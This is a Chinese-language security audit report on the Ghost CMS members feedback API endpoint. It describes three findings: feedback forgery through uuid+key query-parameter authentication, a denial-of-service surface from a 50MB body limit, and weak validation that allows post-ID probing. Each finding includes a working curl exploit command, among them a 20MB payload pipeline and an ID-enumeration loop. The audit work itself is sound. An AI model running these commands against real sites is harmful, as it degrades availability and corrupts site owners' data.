# 接口审计报告

## 1. 审计入口
- 审计函数：`api.feedbackMembers.add`
- 路由/URL：`POST /members/api/feedback`
- 文件位置：
  - [ghost/core/core/server/web/members/app.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/members/app.js):115
  - [ghost/core/core/server/api/endpoints/feedback-members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/feedback-members.js):31
  - [ghost/core/core/server/services/members/middleware.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/middleware.js):87
- 认证要求：`loadMemberSession + authMemberByUuid`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `post_id` | JSON body | string | 是 | 必填 |
| 请求体 | `score` | JSON body | mixed | 是 | 必填，接口未在路由层限制枚举 |
| 查询参数 | `uuid` | query string | string | 是 | 可选，配合 key |
| 查询参数 | `key` | query string | hmac string | 是 | 可选，持有式认证 |
| Labs 开关 | `audienceFeedback` | runtime setting | bool | 否 | 未开启则路由不可用 |

## 3. 数据流分析

1. 路由先经过 `labs.enabledMiddleware('audienceFeedback')`。
2. `bodyParser.json({limit:'50mb'})` 接收请求体。
3. `loadMemberSession` 尝试从 session 恢复 member。
4. `authMemberByUuid` 允许两种认证：
   - 已存在 member session
   - `uuid + key` 查询参数
5. `http(api.feedbackMembers.add)` 仅校验 `post_id` 和 `score` 必填，然后把数据交给 `feedbackService.controller.add(frame)`。

## 4. 漏洞列表

### 漏洞 1: `uuid + key` 持有式认证可代成员提交反馈，存在偏好伪造和数据污染
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  该接口允许通过查询参数 `uuid + key` 完成认证。只要泄露了该对参数，攻击者无需成员 session 即可以受害者身份提交反馈，污染 audience feedback 数据。
- 漏洞触发数据流：
  `uuid/key` -> `authMemberByUuid` -> `feedbackMembers.add` -> `feedbackService.controller.add()`。
- 漏洞触发 URL 参数构造：
  ```http
  POST /members/api/feedback?uuid=UUID&key=HMAC HTTP/1.1
  Content-Type: application/json

  {"post_id":"POST_ID","score":1}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s 'https://target/members/api/feedback?uuid=UUID&key=HMAC' \
    -H 'Content-Type: application/json' \
    --data '{"post_id":"POST_ID","score":1}'
  ```
- 影响：
  可伪造成员满意度、推荐反馈或其他 audience 数据，影响运营分析和后续自动化逻辑。
- 利用前提：
  需要有效 `uuid + key` 或受害者 session。
- 现有防护：
  需要 Labs 功能开启。
- 绕过/失败原因分析：
  核心风险来自持有式查询参数认证。

### 漏洞 2: 50MB JSON body 对仅含 `post_id/score` 的接口明显过大，存在应用层 DoS 面
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  该接口业务上只需要很小的反馈字段，但路由允许 `50mb` JSON body。攻击者可以提交巨大 body 迫使 Node 解析和分配内存，即使后续业务只使用少数键。
- 漏洞触发数据流：
  大体积请求体 -> `bodyParser.json({limit:'50mb'})` -> 内存解析 -> endpoint validation。
- 漏洞触发 URL 参数构造：
  ```http
  POST /members/api/feedback HTTP/1.1
  Content-Type: application/json

  {"post_id":"POST_ID","score":1,"padding":"AAAA....(tens of MB)"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  perl -e 'print "{\"post_id\":\"1\",\"score\":1,\"padding\":\"" . ("A"x20000000) . "\"}"' | \
  curl -s 'https://target/members/api/feedback' \
    -H 'Content-Type: application/json' \
    --data-binary @-
  ```
- 影响：
  可造成成员 API 进程内存压力和请求处理阻塞。
- 利用前提：
  需要接口可达；若开启 `uuid+key` 模式则不需要成员 session。
- 现有防护：
  只有上限，没有更小粒度限制和前置速率控制。
- 绕过/失败原因分析：
  风险来自 body limit 远大于业务需要。

### 漏洞 3: `post_id` 与 `score` 的语义验证较弱，容易被用作数据探针和垃圾反馈注入
- 结论：存在
- 漏洞等级：低
- 漏洞原理：
  路由层只要求字段存在，没有在这里限制 score 范围、post 可见性或重复提交行为。攻击者可反复试探 `post_id` 和异常 score，观察错误差异或污染数据集。
- 漏洞触发数据流：
  `post_id/score` -> endpoint validation(required only) -> feedback service。
- 漏洞触发 URL 参数构造：
  ```http
  POST /members/api/feedback
  {"post_id":"GUESS_ID","score":999}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  for id in 1 2 3 4 5; do
    curl -i 'https://target/members/api/feedback' \
      -H 'Content-Type: application/json' \
      --data "{\"post_id\":\"$id\",\"score\":999}";
  done
  ```
- 影响：
  带来反馈数据完整性下降和对象存在性探测风险。

## 5. 待验证点
- 需要继续审计 `feedbackService.controller.add()` 是否对 `score`、`post_id` 和重复提交做更严格校验。
- 需要确认前台是否会在邮件或链接中暴露 `uuid + key`。

## 6. 结论
该接口的核心问题是 `uuid + key` 持有式认证和过大的 body 限制。即使不形成权限突破，也会明显影响反馈数据可信度和 members API 的 DoS 暴露面。
